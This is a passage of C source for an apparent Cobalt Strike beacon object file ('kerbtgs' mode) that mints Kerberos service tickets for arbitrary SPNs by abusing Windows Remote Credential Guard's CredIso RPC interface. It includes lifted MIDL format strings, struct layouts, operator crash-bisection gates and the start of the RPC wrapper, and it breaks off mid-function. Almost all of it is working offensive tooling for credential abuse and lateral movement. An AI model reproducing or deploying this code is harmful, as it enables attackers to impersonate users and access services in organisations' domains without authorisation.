//dgb_kerbtgs.c - kerbtgs mode: mint a service ticket (kirbi) for an arbitrary
//SPN via the RCG CredIso Kerberos interface (RemoteCallKerb* pickling calls)
//mirrors DumpGuard's tsssp_rdpear_send_kerb_request_service_ticket flow:
//  ComputeTgsChecksum(0x106) -> CreateApReqAuthenticator(0x103)
//  -> TGS-REQ to KDC -> UnpackKdcReplyBody(0x105) -> repack as KRB-CRED

#include "beacon.h"
#include "dgb_kerbtgs.h"
#include "dgb_api.h"
#include "dgb_krb5asn1.h"
#include "dgb_asn1_core.h"
#include "dgb_krb_flow.h"
#include "dgb_tssspasn1.h"
#include "dgb_ntlm_extract.h"

//kerberos CredIso call IDs (rcg_RemoteGuardCallIds.h - verify against the
//header, an off-by-one selects the wrong union arm and the NDR walker
//misreads the struct layout = deterministic RPCRT4 AV)
#define RemoteCallKerbCreateApReqAuthenticator  0x103
#define RemoteCallKerbUnpackKdcReplyBody        0x105
#define RemoteCallKerbComputeTgsChecksum        0x106

//file scope (was function-static): keeps DgbKerbtgsFromTSCreds' frame under the
//4K chkstk threshold; zeroed per run via DgbKerbtgsResetState so the CG key
//blob doesn't persist in the BOF image between runs
static uint8_t g_ktCiKeyBytes[160];
static uint8_t g_ktTgtEndtime[16];   //raw GeneralizedTime value bytes
static wchar_t g_ktAcctSalt[512];    //account salt scratch (same frame budget)

//per-run reset (go_impl)
void DgbKerbtgsResetState(void)
{
    MSVCRT$memset(g_ktCiKeyBytes, 0, sizeof(g_ktCiKeyBytes));
    MSVCRT$memset(g_ktTgtEndtime, 0, sizeof(g_ktTgtEndtime));
    MSVCRT$memset(g_ktAcctSalt, 0, sizeof(g_ktAcctSalt));
}


// ============================================================
//rcg_KerbCredIsoRemote_c.c - MIDL-generated format strings, lifted VERBATIM
//(offset-annotation verified at extraction). interface GUID is all-zeros per
//the stub. DCE pickling offsets: [0]=input(fmt 2), [1]=output(fmt 902)
// ============================================================

static const unsigned char dgb_kerbiso_tfs[1601] = {
    0x00,0x00,0x12,0x01,0x72,0x03,0x2b,0x0d,0x06,0x00,0xf8,0xff,
    0x01,0x00,0x02,0x00,0x48,0x00,0x19,0x00,0x00,0x01,0x00,0x00,
    0x94,0x00,0x01,0x01,0x00,0x00,0xc6,0x00,0x02,0x01,0x00,0x00,
    0xf4,0x00,0x03,0x01,0x00,0x00,0x52,0x01,0x04,0x01,0x00,0x00,
    0x7c,0x01,0x05,0x01,0x00,0x00,0x8a,0x01,0x06,0x01,0x00,0x00,
    0x9e,0x01,0x07,0x01,0x00,0x00,0xae,0x01,0x08,0x01,0x00,0x00,
    0xbe,0x01,0x09,0x01,0x00,0x00,0xd0,0x01,0x0a,0x01,0x00,0x00,
    0xe0,0x01,0x0b,0x01,0x00,0x00,0x0c,0x02,0x0c,0x01,0x00,0x00,
    0x22,0x02,0x0d,0x01,0x00,0x00,0x2a,0x02,0x0e,0x01,0x00,0x00,
    0x32,0x02,0x0f,0x01,0x00,0x00,0x5a,0x02,0x10,0x01,0x00,0x00,
    0x6c,0x02,0x11,0x01,0x00,0x00,0x84,0x02,0x12,0x01,0x00,0x00,
    0x94,0x02,0x13,0x01,0x00,0x00,0xb2,0x02,0x14,0x01,0x00,0x00,
    0x1c,0x00,0x15,0x01,0x00,0x00,0xbe,0x02,0x16,0x01,0x00,0x00,
    0x42,0x00,0x17,0x01,0x00,0x00,0x3c,0x00,0x18,0x01,0x00,0x00,
    0xb2,0x02,0xff,0xff,0x15,0x03,0x04,0x00,0x08,0x5b,0x1b,0x00,
    0x01,0x00,0x19,0x00,0x00,0x00,0x01,0x00,0x02,0x5b,0x1a,0x03,
    0x10,0x00,0x00,0x00,0x06,0x00,0x08,0x40,0x36,0x5b,0x12,0x20,
    0xe6,0xff,0x1a,0x03,0x20,0x00,0x00,0x00,0x00,0x00,0x0f,0x08,
    0x40,0x4c,0x00,0xe3,0xff,0x5b,0x15,0x07,0x08,0x00,0x0b,0x5b,
    0x1a,0x03,0x18,0x00,0x00,0x00,0x06,0x00,0x36,0x36,0x36,0x5b,
    0x12,0x00,0xdc,0xff,0x12,0x00,0xd8,0xff,0x12,0x00,0xe4,0xff,
    0x1b,0x00,0x01,0x00,0x19,0x00,0x04,0x00,0x01,0x00,0x02,0x5b,
    0x1a,0x03,0x10,0x00,0x00,0x00,0x06,0x00,0x08,0x08,0x36,0x5b,
    0x12,0x20,0xe6,0xff,0x1a,0x03,0x18,0x00,0x00,0x00,0x06,0x00,
    0x36,0x36,0x36,0x5b,0x12,0x00,0xe2,0xff,0x12,0x00,0xa4,0xff,
    0x12,0x00,0xb0,0xff,0x1c,0x01,0x02,0x00,0x17,0x55,0x02,0x00,
    0x01,0x00,0x17,0x55,0x00,0x00,0x01,0x00,0x05,0x5b,0x1a,0x03,
    0x10,0x00,0x00,0x00,0x08,0x00,0x06,0x06,0x40,0x36,0x5c,0x5b,
    0x12,0x20,0xde,0xff,0x21,0x03,0x00,0x00,0x17,0x00,0x02,0x00,
    0x01,0x00,0xff,0xff,0xff,0xff,0x00,0x00,0x4c,0x00,0xdc,0xff,
    0x5c,0x5b,0x1a,0x03,0x10,0x00,0x00,0x00,0x08,0x00,0x06,0x06,
    0x40,0x36,0x5c,0x5b,0x12,0x20,0xda,0xff,0x1a,0x03,0x48,0x00,
    0x00,0x00,0x0e,0x00,0x36,0x08,0x40,0x36,0x36,0x36,0x36,0x36,
    0x36,0x08,0x40,0x5b,0x12,0x00,0x3c,0xff,0x12,0x00,0xd4,0xff,
    0x12,0x00,0xa8,0xff,0x12,0x00,0x40,0xff,0x12,0x00,0x2c,0xff,
    0x12,0x00,0x62,0xff,0x12,0x00,0x5e,0xff,0x1a,0x03,0x10,0x00,
    0x00,0x00,0x06,0x00,0x36,0x36,0x5c,0x5b,0x12,0x00,0x4e,0xff,
    0x12,0x00,0x10,0xff,0x1a,0x03,0x20,0x00,0x00,0x00,0x08,0x00,
    0x36,0x36,0x36,0x08,0x08,0x5b,0x12,0x00,0x38,0xff,0x12,0x00,
    0xfa,0xfe,0x12,0x00,0xf6,0xfe,0x1a,0x03,0x18,0x00,0x00,0x00,
    0x08,0x00,0x36,0x36,0x08,0x40,0x5c,0x5b,0x12,0x00,0x1e,0xff,
    0x12,0x00,0xe0,0xfe,0x1a,0x03,0x18,0x00,0x00,0x00,0x08,0x00,
    0x08,0x40,0x36,0x36,0x5c,0x5b,0x12,0x00,0xce,0xfe,0x12,0x00,
    0x04,0xff,0x1a,0x03,0x18,0x00,0x00,0x00,0x06,0x00,0x36,0x36,
    0x36,0x5b,0x12,0x00,0xf4,0xfe,0x12,0x00,0xf0,0xfe,0x12,0x00,
    0xb2,0xfe,0x1a,0x03,0x18,0x00,0x00,0x00,0x08,0x00,0x36,0x36,
    0x08,0x40,0x5c,0x5b,0x12,0x00,0xda,0xfe,0x12,0x00,0x9c,0xfe,
    0x1a,0x03,0x20,0x00,0x00,0x00,0x08,0x00,0x36,0x08,0x40,0x36,
    0x36,0x5b,0x12,0x00,0x8a,0xfe,0x12,0x00,0xc0,0xfe,0x12,0x08,
    0x08,0x5c,0x1b,0x00,0x01,0x00,0x19,0x00,0x0c,0x00,0x01,0x00,
    0x02,0x5b,0x1b,0x00,0x01,0x00,0x19,0x00,0x18,0x00,0x01,0x00,
    0x02,0x5b,0x1a,0x03,0x28,0x00,0x00,0x00,0x0a,0x00,0x36,0x08,
    0x08,0x36,0x08,0x40,0x36,0x5b,0x12,0x00,0x56,0xfe,0x12,0x20,
    0xd2,0xff,0x12,0x20,0xda,0xff,0x1a,0x03,0x08,0x00,0x00,0x00,
    0x04,0x00,0x36,0x5b,0x12,0x00,0x40,0xfe,0x1a,0x03,0x08,0x00,
    0x00,0x00,0x04,0x00,0x36,0x5b,0x12,0x00,0x32,0xfe,0x1a,0x03,
    0x20,0x00,0x00,0x00,0x08,0x00,0x36,0x36,0x36,0x36,0x5c,0x5b,
    0x12,0x00,0x5a,0xfe,0x12,0x00,0x56,0xfe,0x12,0x00,0x18,0xfe,
    0x12,0x00,0x14,0xfe,0x1a,0x03,0x18,0x00,0x00,0x00,0x00,0x00,
    0x08,0x40,0x4c,0x00,0xf6,0xfd,0x5c,0x5b,0x1a,0x03,0x18,0x00,
    0x00,0x00,0x06,0x00,0x36,0x36,0x36,0x5b,0x12,0x00,0xf4,0xfd,
    0x12,0x00,0xf0,0xfd,0x12,0x00,0xda,0xff,0x1a,0x07,0x28,0x00,
    0x00,0x00,0x08,0x00,0x0b,0x36,0x36,0x36,0x36,0x5b,0x12,0x00,
    0x14,0xfe,0x12,0x00,0xc4,0xff,0x12,0x00,0xc0,0xff,0x12,0x00,
    0xce,0xfd,0x1a,0x03,0x18,0x00,0x00,0x00,0x08,0x00,0x08,0x40,
    0x36,0x36,0x5c,0x5b,0x12,0x00,0xf6,0xfd,0x12,0x00,0xb8,0xfd,
    0x1a,0x03,0x18,0x00,0x00,0x00,0x06,0x00,0x36,0x36,0x36,0x5b,
    0x12,0x00,0xe2,0xfd,0x12,0x00,0xde,0xfd,0x12,0x00,0xa0,0xfd,
    0x1b,0x00,0x01,0x00,0x19,0x00,0x10,0x00,0x01,0x00,0x02,0x5b,
    0x1a,0x03,0x20,0x00,0x00,0x00,0x0a,0x00,0x36,0x08,0x08,0x08,
    0x40,0x36,0x5c,0x5b,0x12,0x00,0x80,0xfd,0x12,0x20,0xde,0xff,
    0x15,0x00,0x01,0x00,0x01,0x5b,0x1a,0x03,0x28,0x00,0x00,0x00,
    0x0a,0x00,0x36,0x08,0x08,0x36,0x08,0x40,0x36,0x5b,0x12,0x08,
    0x0b,0x5c,0x12,0x20,0xde,0xfe,0x12,0x20,0xe6,0xfe,0x1a,0x07,
    0x50,0x00,0x00,0x00,0x00,0x00,0x0d,0x40,0x4c,0x00,0x84,0xfc,
    0x5c,0x5b,0x12,0x01,0xa8,0x02,0x2b,0x0d,0x06,0x00,0xf8,0xff,
    0x01,0x00,0x02,0x00,0x38,0x00,0x19,0x00,0x00,0x01,0x00,0x00,
    0x10,0xfd,0x01,0x01,0x00,0x00,0x1a,0xff,0x02,0x01,0x00,0x00,
    0x88,0x00,0x03,0x01,0x00,0x00,0x92,0x00,0x04,0x01,0x00,0x00,
    0xa0,0x00,0x05,0x01,0x00,0x00,0xa8,0x00,0x06,0x01,0x00,0x00,
    0x94,0x00,0x07,0x01,0x00,0x00,0x8e,0x00,0x08,0x01,0x00,0x00,
    0xa6,0x00,0x09,0x01,0x00,0x00,0xc0,0x00,0x0a,0x01,0x00,0x00,
    0xde,0x00,0x0b,0x01,0x00,0x00,0xce,0xfc,0x0c,0x01,0x00,0x00,
    0xea,0x00,0x0d,0x01,0x00,0x00,0xf8,0x00,0x0e,0x01,0x00,0x00,
    0x10,0x01,0x0f,0x01,0x00,0x00,0x22,0x01,0x10,0x01,0x00,0x00,
    0x2a,0x01,0x11,0x01,0x00,0x00,0x32,0x01,0x12,0x01,0x00,0x00,
    0x40,0x01,0x13,0x01,0x00,0x00,0x88,0x01,0x14,0x01,0x00,0x00,
    0xa0,0x01,0x15,0x01,0x00,0x00,0xc8,0x01,0x16,0x01,0x00,0x00,
    0x34,0xff,0x17,0x01,0x00,0x00,0xe8,0x01,0x18,0x01,0x00,0x00,
    0xf6,0x01,0xff,0xff,0x1a,0x03,0x18,0x00,0x00,0x00,0x00,0x00,
    0x4c,0x00,0xce,0xfc,0x08,0x40,0x5c,0x5b,0x1a,0x07,0x20,0x00,
    0x00,0x00,0x00,0x00,0x4c,0x00,0x94,0xfc,0x4c,0x00,0xba,0xfc,
    0x08,0x40,0x5c,0x5b,0x1a,0x03,0x10,0x00,0x00,0x00,0x00,0x00,
    0x4c,0x00,0xaa,0xfc,0x5c,0x5b,0x1a,0x03,0x18,0x00,0x00,0x00,
    0x00,0x00,0x08,0x40,0x4c,0x00,0x9a,0xfc,0x5c,0x5b,0x1a,0x03,
    0x10,0x00,0x00,0x00,0x06,0x00,0x08,0x40,0x36,0x5b,0x12,0x20,
    0x32,0xfc,0x12,0x20,0x02,0x00,0x1b,0x00,0x01,0x00,0x19,0x54,
    0x00,0x00,0x01,0x00,0x02,0x5b,0x1a,0x03,0x10,0x00,0x00,0x00,
    0x06,0x00,0x36,0x36,0x5c,0x5b,0x12,0x08,0x08,0x5c,0x12,0x30,
    0xde,0xff,0x12,0x20,0x02,0x00,0x1b,0x00,0x01,0x00,0x19,0x54,
    0x08,0x00,0x01,0x00,0x02,0x5b,0x1a,0x03,0x18,0x00,0x00,0x00,
    0x06,0x00,0x36,0x36,0x36,0x5b,0x12,0x08,0x08,0x5c,0x12,0x08,
    0x08,0x5c,0x12,0x30,0xda,0xff,0x1a,0x03,0x10,0x00,0x00,0x00,
    0x06,0x00,0x36,0x36,0x5c,0x5b,0x12,0x00,0xf2,0xfb,0x12,0x00,
    0xee,0xfb,0x1a,0x03,0x20,0x00,0x00,0x00,0x08,0x00,0x36,0x36,
    0x36,0x36,0x5c,0x5b,0x12,0x00,0xdc,0xfb,0x12,0x00,0xd8,0xfb,
    0x12,0x00,0xd4,0xfb,0x12,0x00,0xd0,0xfb,0x1a,0x03,0x18,0x00,
    0x00,0x00,0x06,0x00,0x36,0x36,0x36,0x5b,0x12,0x00,0xc0,0xfb,
    0x12,0x00,0xf6,0xfb,0x12,0x00,0xc8,0xfb,0x1a,0x03,0x08,0x00,
    0x00,0x00,0x04,0x00,0x36,0x5b,0x12,0x08,0x01,0x5c,0x1a,0x03,
    0x08,0x00,0x00,0x00,0x04,0x00,0x36,0x5b,0x12,0x00,0x8a,0xfd,
    0x1a,0x03,0x10,0x00,0x00,0x00,0x06,0x00,0x36,0x36,0x5c,0x5b,
    0x12,0x00,0xc6,0xfb,0x12,0x00,0xc2,0xfb,0x1a,0x03,0x18,0x00,
    0x00,0x00,0x06,0x00,0x36,0x36,0x36,0x5b,0x12,0x00,0x78,0xfb,
    0x12,0x00,0xae,0xfb,0x12,0x00,0x80,0xfb,0x1a,0x03,0x20,0x00,
    0x00,0x00,0x0a,0x00,0x4c,0x00,0xd8,0xfb,0x08,0x40,0x36,0x5b,
    0x12,0x20,0xbe,0xfd,0x21,0x03,0x00,0x00,0x09,0x00,0xf8,0xff,
    0x01,0x00,0xff,0xff,0xff,0xff,0x00,0x00,0x4c,0x00,0xda,0xff,
    0x5c,0x5b,0x1a,0x03,0x08,0x00,0xe6,0xff,0x00,0x00,0x08,0x40,
    0x5c,0x5b,0x1a,0x03,0x08,0x00,0x00,0x00,0x04,0x00,0x36,0x5b,
    0x12,0x00,0xe8,0xff,0x12,0x20,0x02,0x00,0x1b,0x00,0x01,0x00,
    0x19,0x54,0x10,0x00,0x01,0x00,0x02,0x5b,0x1a,0x03,0x20,0x00,
    0x00,0x00,0x08,0x00,0x36,0x36,0x36,0x36,0x5c,0x5b,0x12,0x08,
    0x0b,0x5c,0x12,0x08,0x08,0x5c,0x12,0x08,0x08,0x5c,0x12,0x30,
    0xd4,0xff,0x12,0x20,0x02,0x00,0x1b,0x00,0x01,0x00,0x19,0x54,
    0x28,0x00,0x01,0x00,0x02,0x5b,0x1a,0x03,0x38,0x00,0x00,0x00,
    0x0a,0x00,0x36,0x36,0x36,0x36,0x36,0x36,0x36,0x5b,0x12,0x00,
    0xca,0xfa,0x12,0x00,0xc6,0xfa,0x12,0x00,0xc2,0xfa,0x12,0x08,
    0x0b,0x5c,0x12,0x08,0x08,0x5c,0x12,0x08,0x08,0x5c,0x12,0x30,
    0xc6,0xff,0x1a,0x03,0x10,0x00,0x00,0x00,0x06,0x00,0x36,0x36,
    0x5c,0x5b,0x12,0x08,0x08,0x5c,0x12,0x30,0x62,0xfe,0x1a,0x03,
    0x08,0x00,0x00,0x00,0x04,0x00,0x36,0x5b,0x12,0x00,0xa0,0xfa,
    0x1a,0x07,0x40,0x00,0x00,0x00,0x00,0x00,0x0d,0x08,0x4c,0x00,
    0x4e,0xfd,0x5c,0x5b,0x00
};

//ProcFormatString (empty) + FormatStringOffsetTable ({0})
static const unsigned char dgb_kerbiso_pfs[1] = { 0x00 };
static const unsigned short dgb_kerbiso_fsot[1] = { 0 };

//DCE_TypePicklingOffsets: [0]=PKerbCredIsoRemoteInput (fmt 2),
//[1]=PKerbCredIsoRemoteOutput (fmt 902)
static const unsigned long dgb_kerbiso_dce_offsets[2] = { 2, 902 };
static const unsigned long* dgb_kerbiso_type_offsets[2] = { dgb_kerbiso_dce_offsets, NULL };

static const MIDL_TYPE_PICKLING_INFO dgb_kerbiso_pickling_info = {
    0x33205054,   //signature & version: TP 1
    0x3,          //flags: Oicf NewCorrDesc
    { 0, 0, 0 }
};

static const RPC_SYNTAX_IDENTIFIER dgb_kerbiso_transfer_syntax =
    {{0x8A885D04,0x1CEB,0x11C9,{0x9F,0xE8,0x08,0x00,0x2B,0x10,0x48,0x60}},{2,0}};

static handle_t dgb_kerbiso_auto_handle = NULL;

static MIDL_SYNTAX_INFO dgb_kerbiso_syntax_info[1];
static MIDL_STUB_DESC dgb_kerbiso_stub_desc;
static MIDL_STUBLESS_PROXY_INFO dgb_kerbiso_proxy_info;
static RPC_CLIENT_INTERFACE dgb_kerbiso_rpc_client_if;
static BOOL dgb_kerbiso_stub_inited = FALSE;

//NDR 2.0 syntax info only (same deviation as the NTLM descriptor set: we
//only create NDR-2.0 pickling handles, NDR64 is never consulted)
static void dgb_kerbiso_stub_init_once(void)
{
    if (dgb_kerbiso_stub_inited) return;

    MSVCRT$memset(&dgb_kerbiso_rpc_client_if, 0, sizeof(dgb_kerbiso_rpc_client_if));
    dgb_kerbiso_rpc_client_if.Length = sizeof(RPC_CLIENT_INTERFACE);
    //InterfaceId: all-zeros v1.0 (the IDL uuid is commented out in the stub)
    dgb_kerbiso_rpc_client_if.InterfaceId.SyntaxVersion.MajorVersion = 1;
    dgb_kerbiso_rpc_client_if.TransferSyntax = dgb_kerbiso_transfer_syntax;
    dgb_kerbiso_rpc_client_if.InterpreterInfo = &dgb_kerbiso_proxy_info;
    dgb_kerbiso_rpc_client_if.Flags = 0x02000000;

    MSVCRT$memset(&dgb_kerbiso_stub_desc, 0, sizeof(dgb_kerbiso_stub_desc));
    dgb_kerbiso_stub_desc.RpcInterfaceInformation = &dgb_kerbiso_rpc_client_if;
    dgb_kerbiso_stub_desc.pfnAllocate = dgb_midl_user_allocate;
    dgb_kerbiso_stub_desc.pfnFree = dgb_midl_user_free;
    dgb_kerbiso_stub_desc.IMPLICIT_HANDLE_INFO.pAutoHandle = &dgb_kerbiso_auto_handle;
    dgb_kerbiso_stub_desc.pFormatTypes = dgb_kerbiso_tfs;
    dgb_kerbiso_stub_desc.fCheckBounds = 1;
    dgb_kerbiso_stub_desc.Version = 0x60001;
    dgb_kerbiso_stub_desc.MIDLVersion = 0x8010274;
    dgb_kerbiso_stub_desc.mFlags = 0x2000001;
    dgb_kerbiso_stub_desc.ProxyServerInfo = &dgb_kerbiso_proxy_info;

    MSVCRT$memset(dgb_kerbiso_syntax_info, 0, sizeof(dgb_kerbiso_syntax_info));
    dgb_kerbiso_syntax_info[0].TransferSyntax = dgb_kerbiso_transfer_syntax;
    dgb_kerbiso_syntax_info[0].ProcString = dgb_kerbiso_pfs;
    dgb_kerbiso_syntax_info[0].FmtStringOffset = dgb_kerbiso_fsot;
    dgb_kerbiso_syntax_info[0].TypeString = dgb_kerbiso_tfs;

    MSVCRT$memset(&dgb_kerbiso_proxy_info, 0, sizeof(dgb_kerbiso_proxy_info));
    dgb_kerbiso_proxy_info.pStubDesc = &dgb_kerbiso_stub_desc;
    dgb_kerbiso_proxy_info.ProcFormatString = dgb_kerbiso_pfs;
    dgb_kerbiso_proxy_info.FormatStringOffset = dgb_kerbiso_fsot;
    dgb_kerbiso_proxy_info.pTransferSyntax = (PRPC_SYNTAX_IDENTIFIER)&dgb_kerbiso_transfer_syntax;
    dgb_kerbiso_proxy_info.nCount = 1;
    dgb_kerbiso_proxy_info.pSyntaxInfo = dgb_kerbiso_syntax_info;

    dgb_kerbiso_stub_inited = TRUE;
}


//managed (unmanaged-memory) layouts per rcg_KerbCredIsoRemote.idl

#pragma pack(push, 8)
typedef struct _DG_KERBISO_ASN1_DATA {
    uint32_t Pdu;
    uint32_t Length;
    char*    Asn1Buffer;
} DGB_KERBISO_ASN1_DATA;

typedef struct _DG_IUM_OCTET_STRING {
    uint32_t Length;
    unsigned char* Value;
} DGB_IUM_OCTET_STRING;

typedef struct _DG_KERBISO_REMOTE_ENCRYPTION_KEY {
    void* CredIsoObj;          //[ignore]
    int32_t KeyType;
    DGB_IUM_OCTET_STRING KeyValue;
} DGB_KERBISO_REMOTE_ENCRYPTION_KEY;

typedef struct _DG_KERBISO_INTERNAL_NAME {
    int16_t  NameType;
    uint16_t NameCount;
    DGB_IUM_UNICODE_STRING* Names;
} DGB_KERBISO_INTERNAL_NAME;

//ComputeTgsChecksum (0x106) input arm
typedef struct _DG_KERB_MES_CTC_INPUT {
    int32_t CallId;
    DGB_KERBISO_ASN1_DATA* RequestBody;
    DGB_KERBISO_REMOTE_ENCRYPTION_KEY* Key;
    uint32_t ChecksumType;
} DGB_KERB_MES_CTC_INPUT;

//CreateApReqAuthenticator (0x103) input arm
typedef struct _DG_KERB_MES_CARA_INPUT {
    int32_t CallId;
    DGB_KERBISO_REMOTE_ENCRYPTION_KEY* EncryptionKey;
    uint32_t SequenceNumber;
    DGB_KERBISO_INTERNAL_NAME* ClientName;
    DGB_IUM_UNICODE_STRING* ClientRealm;
    LARGE_INTEGER* SkewTime;                       //optional
    DGB_KERBISO_REMOTE_ENCRYPTION_KEY* SubKey;      //optional
    DGB_KERBISO_ASN1_DATA* AuthData;                //optional
    DGB_KERBISO_ASN1_DATA* GssChecksum;             //optional
    uint32_t KeyUsage;
} DGB_KERB_MES_CARA_INPUT;

//UnpackKdcReplyBody (0x105) input arm
typedef struct _DG_KERB_MES_UKRB_INPUT {
    int32_t CallId;
    DGB_KERBISO_ASN1_DATA* EncryptedData;
    DGB_KERBISO_REMOTE_ENCRYPTION_KEY* Key;
    DGB_KERBISO_REMOTE_ENCRYPTION_KEY* StrengthenKey; //optional
    uint32_t Pdu;
    uint32_t KeyUsage;
} DGB_KERB_MES_UKRB_INPUT;

//output arms (top struct = CallId, Status, union arm by CallId)
typedef struct _DG_KERB_MES_CTC_OUTPUT {
    int32_t CallId;
    int32_t Status;
    DGB_KERBISO_ASN1_DATA Checksum;
} DGB_KERB_MES_CTC_OUTPUT;

typedef struct _DG_KERB_MES_CARA_OUTPUT {
    int32_t CallId;
    int32_t Status;
    LARGE_INTEGER AuthenticatorTime;
    DGB_KERBISO_ASN1_DATA Authenticator;
    int32_t KerbProtocolError;
} DGB_KERB_MES_CARA_OUTPUT;

typedef struct _DG_KERB_MES_UKRB_OUTPUT {
    int32_t CallId;
    int32_t Status;
    int32_t KerbProtocolError;
    DGB_KERBISO_ASN1_DATA ReplyBody;
} DGB_KERB_MES_UKRB_OUTPUT;

//NegotiateVersion (0x100) arms (ktneg diagnostic). NOTE: the request union
//sits at offset 8 in the top struct (its pointer arms force 8-alignment), so
//a leading scalar arm field needs explicit padding to land at offset 8
typedef struct _DG_KERB_MES_NEG_INPUT {
    int32_t CallId;
    uint32_t _pad;
    uint32_t MaxSupportedVersion;
} DGB_KERB_MES_NEG_INPUT;

typedef struct _DG_KERB_MES_NEG_OUTPUT {
    int32_t CallId;
    int32_t Status;
    uint32_t VersionToUse;
} DGB_KERB_MES_NEG_OUTPUT;
#pragma pack(pop)

//compile-time layout guards vs the IDL (Zp8). a drift here makes the NDR
//walker misread the struct
#include <stddef.h>
_Static_assert(sizeof(DGB_KERBISO_ASN1_DATA) == 16, "KERBISO_ASN1_DATA layout");
_Static_assert(sizeof(DGB_IUM_OCTET_STRING) == 16, "IUM_OCTET_STRING layout");
_Static_assert(sizeof(DGB_KERBISO_REMOTE_ENCRYPTION_KEY) == 32, "REMOTE_ENCRYPTION_KEY layout");
_Static_assert(offsetof(DGB_KERBISO_REMOTE_ENCRYPTION_KEY, KeyType) == 8, "key KeyType offset");
_Static_assert(offsetof(DGB_KERBISO_REMOTE_ENCRYPTION_KEY, KeyValue) == 16, "key KeyValue offset");
_Static_assert(sizeof(DGB_KERBISO_INTERNAL_NAME) == 16, "INTERNAL_NAME layout");
_Static_assert(sizeof(DGB_IUM_UNICODE_STRING) == 16, "IUM_UNICODE_STRING layout");
_Static_assert(sizeof(DGB_KERB_MES_CTC_INPUT) == 32, "CTC input size");
_Static_assert(offsetof(DGB_KERB_MES_CTC_INPUT, RequestBody) == 8, "CTC RequestBody offset");
_Static_assert(offsetof(DGB_KERB_MES_CTC_INPUT, Key) == 16, "CTC Key offset");
_Static_assert(offsetof(DGB_KERB_MES_CTC_INPUT, ChecksumType) == 24, "CTC ChecksumType offset");
_Static_assert(sizeof(DGB_KERB_MES_CARA_INPUT) == 80, "CARA input size");
_Static_assert(offsetof(DGB_KERB_MES_CARA_INPUT, SequenceNumber) == 16, "CARA SequenceNumber offset");
_Static_assert(offsetof(DGB_KERB_MES_CARA_INPUT, KeyUsage) == 72, "CARA KeyUsage offset");
_Static_assert(sizeof(DGB_KERB_MES_UKRB_INPUT) == 40, "UKRB input size");
_Static_assert(offsetof(DGB_KERB_MES_UKRB_INPUT, StrengthenKey) == 24, "UKRB StrengthenKey offset");
_Static_assert(offsetof(DGB_KERB_MES_UKRB_INPUT, Pdu) == 32, "UKRB Pdu offset");
_Static_assert(sizeof(DGB_KERB_MES_CTC_OUTPUT) == 24, "CTC output size");
_Static_assert(sizeof(DGB_KERB_MES_CARA_OUTPUT) == 40, "CARA output size");
_Static_assert(sizeof(DGB_KERB_MES_UKRB_OUTPUT) == 32, "UKRB output size");
_Static_assert(offsetof(DGB_KERB_MES_NEG_INPUT, MaxSupportedVersion) == 8, "NEG input arm offset");
_Static_assert(offsetof(DGB_KERB_MES_NEG_OUTPUT, VersionToUse) == 8, "NEG output arm offset");

//ktstage gate: when ktstage:<n> was passed, stop the chain cleanly right
//before the named RPC-touching call - crash bisection for environments where
//beacon output is lost on a hard crash (the last COMPLETED stage is known
//from the beacon log, so the crashing stage identifies the faulting call).
//g_ktStage < 0 means the knob was not passed (ktstage:0 is a real stage).
//dev builds only - prod replaces call sites with the constant-false KT_GATE
//macro so no gate strings or branches are emitted
#ifndef DGB_PROD
BOOL DgbKtGate(int n, const char* what)
{
    if (g_ktStage < 0 || g_ktStage != n) return FALSE;
    g_ktStopped = 1;
    BeaconPrintf(CALLBACK_OUTPUT,
        "[DGB] ktstage:%d - chain clean so far; halting before %s", n, what);
    return TRUE;
}
#endif

//verbose hexdump helpers (defined with the kerbtgs helpers below; no-op
//macros in prod so neither the strings nor the calls are emitted)
#ifdef DGB_PROD
#define kt_dbg_hexdump(stage, der, derLen, cOff, cLen) do { } while (0)
#define kt_dbg_head(stage, der, derLen, cOff, cLen)    do { } while (0)
#else
static void kt_dbg_hexdump(const char* stage, const uint8_t* der, uint32_t derLen,
                           uint32_t cOff, uint32_t cLen);
#endif

//generic KerbCredIso engine call: encode input via rpcrt4 pickling, prepend
//the CredIso header, call Layer 2 (sealed TSRemoteGuardInnerPacket + RDPEAR
//LSA call), then engine-decode the response into an engine-allocated output
//struct. mirrors tsssp_rdpear_handle_rpc_data for the Kerberos package.
//inputStruct: address of the managed input struct (top type is FC_UP, so the
//engine receives the address of that pointer internally).
//gateBase: ktstage sub-gates are gateBase+1..gateBase+6

static BOOL dgb_kerbiso_call(
    void* inputStruct,
    void** ppOut,             //engine-allocated output (free with dgb_midl_user_free)
    ULONG_PTR tssspCtxHigh,
    int gateBase)
{
    *ppOut = NULL;

    if (!g_api.pMesEncodeDynBufferHandleCreate || !g_api.pMesBufferHandleReset ||
        !g_api.pMesHandleFree || !g_api.pNdrMesTypeAlignSize3 ||
        !g_api.pNdrMesTypeEncode3 || !g_api.pNdrMesTypeDecode3) {
        BeaconPrintf(CALLBACK_ERROR, "[DGB] kerbtgs: the rpcrt4 pickling engine is unavailable");
        return FALSE;
    }

    dgb_kerbiso_stub_init_once();

    //cheap descriptor sanity before touching the engine (a crash here costs
    //the whole beacon process)
    DGB_DBG("[DGB] kerbtgs: engine exports create=%p reset=%p free=%p align=%p enc=%p dec=%p",
        (void*)g_api.pMesEncodeDynBufferHandleCreate,
        (void*)g_api.pMesBufferHandleReset,
        (void*)g_api.pMesHandleFree,
        (void*)g_api.pNdrMesTypeAlignSize3,
        (void*)g_api.pNdrMesTypeEncode3,
        (void*)g_api.pNdrMesTypeDecode3);
    DGB_DBG("[DGB] kerbtgs: stub descriptor alloc=%p free=%p tfs=%p proxy=%p",
        (void*)dgb_kerbiso_stub_desc.pfnAllocate, (void*)dgb_kerbiso_stub_desc.pfnFree,
        (void*)dgb_kerbiso_stub_desc.pFormatTypes, (void*)dgb_kerbiso_stub_desc.ProxyServerInfo);

    BOOL ok = FALSE;
    handle_t hMes = NULL;
    char* pDynBuf = NULL;
    ULONG dynSize = 0;
    uint8_t* encBuf = NULL;
    DGB_BUFFER l2Input = {0};
    DGB_BUFFER l2Output = {0};
    DGB_BUFFER decodedParams = {0};

    //FC_UP top type: the engine receives the address of a pointer variable
    void* pIn = inputStruct;

    DGB_DBG("[DGB] kerbtgs: invoking MesEncodeDynBufferHandleCreate");
    if (KT_GATE(gateBase + 1, "MesEncodeDynBufferHandleCreate")) return FALSE;
    RPC_STATUS rst = g_api.pMesEncodeDynBufferHandleCreate(&pDynBuf, &dynSize, &hMes);
    DGB_DBG("[DGB] kerbtgs: MesEncodeDynBufferHandleCreate => 0x%08X (hMes=%p)",
        (unsigned)rst, hMes);
    if (rst != RPC_S_OK || !hMes) {
